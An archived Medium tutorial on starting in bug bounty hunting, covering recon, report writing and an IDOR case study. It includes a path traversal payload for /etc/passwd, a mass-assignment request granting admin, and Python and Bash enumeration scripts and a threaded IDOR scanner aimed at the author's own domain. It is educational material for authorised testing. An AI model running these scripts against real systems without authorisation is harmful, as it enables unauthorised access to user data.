# Bug Bounty Tips

- **Source URL:** https://medium.com/@appsecwarrior/bug-bounty-tips-from-zero-to-first-payout-6bd8c9df0c48?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250821172652/https://medium.com/@appsecwarrior/bug-bounty-tips-from-zero-to-first-payout-6bd8c9df0c48
- **Fetched:** 2026-12-13
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9638 (id 9638)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Bug Bounty Tips: From Zero to First Payout

Breaking into **bug bounty hunting** can be overwhelming — where do you start? How do you find your first critical vulnerability? And most importantly, how do you turn your skills into cash?

In this guide, I’ll share **proven strategies** to go from **zero to your first bug bounty payout**, based on real-world experience and lessons from top hunters.

# 1. Start with the Right Mindset

Bug bounty hunting is **not a get-rich-quick scheme**. It requires persistence, continuous learning, and a hacker’s curiosity.

✅ **Focus on learning** before chasing rewards.

✅ **Expect rejection** — many reports get marked as duplicates or invalid.

✅ **Celebrate small wins** (even low-severity bugs build credibility).

# 2. Learn the Basics of Web Security

Before diving in, master the **OWASP** vulnerabilities category:

1. **Injection (SQLi, Command Injection)**
2. **Broken Authentication**
3. **Sensitive Data Exposure**
4. **XML External Entities (XXE)**
5. **Broken Access Control (IDOR, Privilege Escalation)**
6. **Security Misconfigurations**
7. **Cross-Site Scripting (XSS)**
8. **Insecure Deserialization**
9. **Using Components with Known Vulnerabilities**
10. **Insufficient Logging & Monitoring**
11. **SSRF**
12. **Business Logic Vulnerability**

**Free Resources:**

# 3. Pick the Right Targets

As a beginner, avoid **massive programs like Google or Facebook** — they get thousands of reports. Instead:

✅ **Look for “VDP” (Vulnerability Disclosure Programs)** — No payout, but great for practice.

✅ **Focus on private programs** (less competition).

✅ **Try niche targets** (APIs, mobile apps, IoT devices).

**Best Platforms to Start:**

# 4. Use a Structured Approach

Randomly clicking around won’t work. Follow a **methodology**:

## Step 1: Reconnaissance

- Find subdomains (`subfinder`, `amass`, `crt.sh`)
- Check for open ports (`nmap`, `masscan`)
- Wayback Machine for old endpoints (`waybackurls`)

## Step 2: Vulnerability Hunting

- **Automated Scanning** (Burp Suite, Nuclei, ZAP)
- **Manual Testing** (Focus on logic flaws, business logic bugs)
- **API Testing** (Postman, Burp Suite + API endpoints)

## Step 3: Exploitation & Reporting

- **Reproduce the bug** clearly.
- **Write a professional report** (Impact, Steps to Reproduce, Fix).

# 5. Find Low-Hanging Fruit First

Some bugs are **easier to find** and often overlooked:

🔹 **Cross-Site Scripting (XSS)** — Check input fields, URLs, and DOM-based XSS.

🔹 **IDOR (Insecure Direct Object Reference)** — Change `?id=123` to `?id=124`.

🔹 **Information Leakage** – Check `/robots.txt`, `.git/`, debug pages.

🔹 **Misconfigured Cloud Storage** – Look for open S3 buckets, Firebase databases.

# 6. Avoid Common Beginner Mistakes

❌ **Skipping recon** (You’ll miss easy bugs).

❌ **Submitting low-quality reports** (No PoC, unclear steps).

❌ **Giving up too soon** (Most hunters quit before their first payout).

# 7. Build Reputation & Scale Up

- **Start with small bounties** (100−500 bugs).
- **Network with other hackers** (Twitter, Discord, BH forums).
- **Learn from rejected reports** (Why was it marked duplicate?).

# 💡 Specialized Attack Vectors

# 8. Breaking Business Logic: The $$$ Bugs

- **Pricing manipulation** (e.g., adding negative quantities)
- **Bypassing OTP/2FA** (Time-based, response tampering)
- **Race Conditions** (Parallel requests for double credits)

# 9. Mobile App Hacking: Android & iOS Pentesting

- **Frida hooks** to bypass root/jailbreak detection
- **Burp + ProxyDroid** for MITM attacks
- **Deplink hijacking** in poorly configured apps

# 10. The Anatomy of a Perfect Bug Report

A well-structured report includes:

## 📌 Title (Clear & Concise)

🚫 **Bad:** *“Possible security issue in login”*

✅ **Good:** *“Unrestricted Account Takeover via JWT Manipulation”*

## 📌 Vulnerability Type

- **CWE-ID** (e.g., CWE-79 for XSS)
- **OWASP Category** (e.g., Broken Access Control)

## 📌 Affected URL/Endpoint

- Exact location (`https://api.appsecwarrior.com/v1/user/profile`)

## 📌 Steps to Reproduce (Most Important!)

🔹 **Write like a recipe** — anyone should be able to follow it.

🔹 Include:

- **Request/Response samples** (with `curl` or Burp snippets)
- **Screenshots/Video PoC** ([Loom](https://www.loom.com/) or [Asciinema](https://asciinema.org/) for complex bugs)

**Example:**

1. Visit [https://appsecwarrior.com/login](https://example.com/login.)
[.](https://example.com/login.)
2. Intercept the request in Burp and modify the `user_id` parameter to `admin`.
3. Observe that you gain access to the admin panel.

## 📌 Impact (Why This Matters)

- **“An attacker can steal all user data.”**
- **“This allows full account takeover.”**
- **“Leads to remote code execution on the server.”**

## 📌 Suggested Fix

- **“Implement server-side JWT validation.”**
- **“Add role-based access control (RBAC) checks.”**

## 📌 Common Reasons Reports Get Rejected

❌ **No Proof of Concept (PoC)** — “Trust me, it’s vulnerable” doesn’t work.

❌ **Vague Reproduction Steps** — Missing key details.

❌ **Duplicate Reports** — Always search existing submissions first.

❌ **Low Severity** — “Missing HTTP Security Headers” rarely pays.

❌ **Out of Scope** — Check the program rules before testing!

# 11. Case Study: How to Exploit IDOR Like a Pro

**Insecure Direct Object References (IDOR)** are among the **most common and lucrative** vulnerabilities in bug bounty programs. When exploited correctly, they can lead to **data breaches, account takeovers, and even admin access**.

This guide will teach you:

🔍 **How to find IDOR vulnerabilities** (even in modern apps)

💣 **Advanced exploitation techniques** (beyond `?id=123`)

💰 **How to maximize bounties** by proving critical impact

# 1. What is IDOR?

**IDOR occurs when an app exposes internal objects (like user IDs, files, or database keys) without proper authorization checks.**

## Classic Example:

```
https://api.appsecwarrior.com/v1/user/profile?id=123 → Returns YOUR data  
https://api.appsecwarrior.com/v1/user/profile?id=459 → Returns ANOTHER USER’S data (BINGO!)
```
# 2. Where to Hunt for IDORs

## ✅ High-Probability Targets:

- **User profiles** (`/api/user/{id}`)
- **Order histories** (`/orders?user_id=XXX`)
- **File downloads** (`/download?file=invoice.pdf`)
- **API endpoints** (Especially **REST** and **GraphQL**)
- **UIDs in JWT tokens** (Decode and tamper)

## 🔎 Recon Tips:

- **Burp Proxy:** Watch for `id`, `user_id`, `uuid`, `account_id` in requests.
- **JavaScript Files:** Search for `/v1/user/` + `id` in `.js` files.
- **API Docs:** Look for `/swagger/`, `/redoc/`, or `/graphql`.

# 3. Beyond Basic IDOR: Advanced Techniques

## 🔑 Technique #1: UUID Manipulation

Many apps use **UUIDs** instead of sequential IDs:

`/user/6d3a4e60-1a9b-11ee-be56-0242ac120002`
**Try:**

- **Brute-forcing UUIDs** (Use tools like `uuid-generator`)
- **Predicting UUIDs** (Time-based, version 1 UUIDs are predictable)

## 📂 Technique #2: File & Directory IDOR

`/download?file=../../etc/passwd  (Path Traversal + IDOR)`
**Pro Tip:** Check **export functions** (PDF, CSV) for hidden data leaks.

## 🔄 Technique #3: Mass Assignment

Some APIs accept **JSON/XML input with internal fields**:

```
POST /api/update_profile  
{ "user_id": 123, "role": "admin" }
```
**Try adding unexpected parameters!**

# 🔗 Technique #4: Chaining IDOR with Other Bugs

- **IDOR + XSS** → Steal the victim’s session via a malicious link.
- **IDOR + CSRF** → Force victims to change their data.
- **IDOR + RCE**→ force victims to unknowingly change their data.

# 4. Bypassing Defenses (Modern Apps)

Many apps now implement **defenses like:**

- **Hashed IDs** (e.g., `user_id=md5("123_salt")`)
- **JWT-based access control**

# 🚀 How to Break Them:

- **Brute-force hashes** if the salt is weak (use `hashcat`).
- **Decode JWTs** and tamper with `user_id` (if unsigned).
- **Check for secondary references** (e.g., `GET /me` leaks your real ID).

# 5. Script for Different Attacks

# 1. Testing for Data Leakage (Basic IDOR)

```
import requests
for id in range(1,100):  
    r = requests.get(f"https://api.appsecwarrior.com/user/{id}")  
    if r.status_code == 200:  # If accessible
        print(f"ID {id} is accessible! Data: {r.text[:50]}...")
```
# 2. Checking for Privilege Escalation

```
if "role\":\"admin" in r.text:  # Check for admin role
    print(f"Admin access via ID {id}!")
```
# 3. Testing POST Requests (Mass Assignment)

```
data = {"user_id": id, "role": "admin"}
r = requests.post("https://api.appsecwarrior.com/update_role", json=data)
if "success" in r.text:
    print(f"Role changed for ID {id}!")
```
# 4. Adding Headers (For Auth APIs)

```
headers = {"Authorization": "Bearer YOUR_TOKEN"}
r = requests.get(f"https://api.appsecwarrior.com/user/{id}", headers=headers)
```
# When NOT to Use This Script

❌ **Rate-limited APIs** (You’ll get blocked)

❌ **Hashed/Encrypted IDs** (Unless you crack them first)

❌ **Strict permission systems** (JWT-based auth with strong checks)

# Pro Tips for Effective IDOR Hunting

1. **Combine with Burp Suite**

- Use **Burp Intruder** for more advanced fuzzing
- Try **“Cluster Bomb”** attacks for multiple parameters

**2. Check for Indirect References**

- Sometimes IDs appear in **JWT tokens** or **response headers**

**3. Automate with Bash (for Quick Tests)**

`for i in {1..100}; do curl -s "https://api.appsecwarrior.com/user/$i" | grep "admin"; done`
**4. Always Check for:**

- **Horizontal escalation** (accessing other users’ data)
- **Vertical escalation** (gaining admin rights)

Python script that uses wordlists to test for IDOR vulnerabilities, including support for UUIDs, hashed IDs, and custom patterns.

```
import requests
from concurrent.futures import ThreadPoolExecutor
def test_idor(target_url, identifier, cookies=None, headers=None):
    """
    Test a single ID for IDOR vulnerability
    """
    try:
        response = requests.get(
            target_url.replace("FUZZ", str(identifier)),
            cookies=cookies,
            headers=headers,
            timeout=5
        )
        
        # Check for successful access
        if response.status_code == 200:
            # Detect potential sensitive data patterns
            sensitive_keywords = [
                "password", "email", "ssn", "credit_card",
                "admin", "privileged", "token", "secret"
            ]
            
            if any(keyword in response.text.lower() for keyword in sensitive_keywords):
                return (True, identifier, "Sensitive data exposed")
            
            return (True, identifier, "Access granted")
            
    except Exception as e:
        return (False, identifier, f"Error: {str(e)}")
    
    return (False, identifier, "Access denied")
def idor_scan(base_url, wordlist_file, threads=5, cookies=None, headers=None):
    """
    Main scanning function with wordlist support
    """
    print(f"[*] Starting IDOR scan for {base_url}")
    
    # Load wordlist
    with open(wordlist_file, 'r') as f:
        identifiers = [line.strip() for line in f if line.strip()]
    
    print(f"[*] Loaded {len(identifiers)} test cases from {wordlist_file}")
    
    vulnerable = []
    
    with ThreadPoolExecutor(max_workers=threads) as executor:
        futures = []
        for identifier in identifiers:
            futures.append(
                executor.submit(
                    test_idor,
                    base_url,
                    identifier,
                    cookies,
                    headers
                )
            )
        
        for future in futures:
            result, identifier, message = future.result()
            if result:
                print(f"[+] Vulnerable ID found: {identifier} - {message}")
                vulnerable.append(identifier)
    
    print(f"\n[+] Scan complete. Found {len(vulnerable)} vulnerable IDs")
    return vulnerable
if __name__ == "__main__":
    # Example usage
    TARGET_URL = "https://api.appsecwarrior.com/user/FUZZ/profile"  # FUZZ will be replaced
    WORDLIST = "idor_wordlist.txt"
    CUSTOM_HEADERS = {"Authorization": "Bearer YOUR_TOKEN"}  # Optional
    COOKIES = {"session": "YOUR_SESSION_COOKIE"}  # Optional
    
    vulnerable_ids = idor_scan(
        base_url=TARGET_URL,
        wordlist_file=WORDLIST,
        threads=10,
        cookies=COOKIES,
        headers=CUSTOM_HEADERS
    )
```
# 6. Automated IDOR Hunting

# Tools to Speed Up Your Workflow:

- **Burp Suite + Autorize** (Auto-test for access control flaws)
- **Param Miner** (Find hidden parameters)
- **Arjun** (Discover API parameters for testing)
